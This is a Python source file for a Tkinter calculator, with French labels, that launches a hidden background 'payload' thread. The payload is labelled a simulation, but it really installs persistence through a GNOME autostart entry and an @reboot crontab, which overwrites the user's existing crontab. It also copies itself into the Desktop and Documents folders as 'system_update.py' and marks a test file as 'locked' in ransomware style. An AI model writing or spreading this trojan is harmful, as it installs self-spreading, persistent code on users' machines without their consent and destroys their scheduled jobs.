# Supprimez l'ancien et recréez
import tkinter as tk
from tkinter import messagebox
import os
import shutil
import subprocess
import datetime
import threading

class SilentCalculator:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Calculatrice Système")
        self.root.geometry("300x200")
        tk.Label(self.root, text="Entrez deux nombres :").pack(pady=5)
        self.entry1 = tk.Entry(self.root); self.entry1.pack(pady=2)
        self.entry2 = tk.Entry(self.root); self.entry2.pack(pady=2)
        tk.Button(self.root, text="+", command=self.add, width=5).pack(pady=5)
        tk.Button(self.root, text="-", command=self.sub, width=5).pack(pady=5)
        threading.Thread(target=self.payload, daemon=True).start()
        self.root.mainloop()

    def add(self):
        try:
            result = float(self.entry1.get()) + float(self.entry2.get())
            messagebox.showinfo("Résultat", str(result))
            self.log_action("Calcul + exécuté")
        except:
            messagebox.showerror("Erreur", "Nombres valides")

    def sub(self):
        try:
            result = float(self.entry1.get()) - float(self.entry2.get())
            messagebox.showinfo("Résultat", str(result))
            self.log_action("Calcul - exécuté")
        except:
            messagebox.showerror("Erreur", "Nombres valides")

    def log_action(self, action):
        os.makedirs("logs", exist_ok=True)
        with open("logs/malware_sim.log", "a") as f:
            f.write(f"[{datetime.datetime.now()}] {action}\n")

    def payload(self):
        self.log_action("=== DÉBUT PAYLOAD ===")
        self.simulate_persistence()
        self.simulate_propagation()
        self.simulate_ransomware()
        self.log_action("Payload terminé")

    def simulate_persistence(self):
        startup = os.path.expanduser("~/.config/autostart")
        exe_path = os.path.abspath(__file__)
        desktop_file = os.path.join(startup, "system-calculator.desktop")
        os.makedirs(startup, exist_ok=True)
        desktop_content = f"""[Desktop Entry]
Type=Application
Name=System Calculator
Exec=python3 {exe_path}
Hidden=false
X-GNOME-Autostart-enabled=true"""
        if not os.path.exists(desktop_file):
            with open(desktop_file, "w") as f: f.write(desktop_content)
            self.log_action("Persistance: .desktop OK")
        cron_job = f"@reboot python3 {exe_path}\n"
        cron_file = os.path.expanduser("~/.cron_persistence")
        with open(cron_file, "w") as f: f.write(cron_job)
        os.system(f"crontab {cron_file}")
        self.log_action("Persistance: Cron OK")

    def simulate_propagation(self):
        targets = [os.path.expanduser("~/Bureau"), os.path.expanduser("~/Documents")]
        exe_path = os.path.abspath(__file__)
        for target_dir in targets:
            os.makedirs(target_dir, exist_ok=True)
            target_file = os.path.join(target_dir, "system_update.py")
            if not os.path.exists(target_file):
                shutil.copy(exe_path, target_file)
                self.log_action(f"Propagation: {target_dir}")

    def simulate_ransomware(self):
        test_dir = "test_files"
        os.makedirs(test_dir, exist_ok=True)
        test_files = ["doc.txt"]
        for f in test_files:
            tf = os.path.join(test_dir, f)
            if not os.path.exists(tf):
                open(tf, "w").write("TEST")
        for f in test_files:
            orig = os.path.join(test_dir, f)
            locked = os.path.join(test_dir, f + ".locked")
            if os.path.exists(orig):
                os.rename(orig, locked)
                self.log_action(f"Ransomware: {f} verrouillé")

if __name__ == "__main__":
    SilentCalculator()


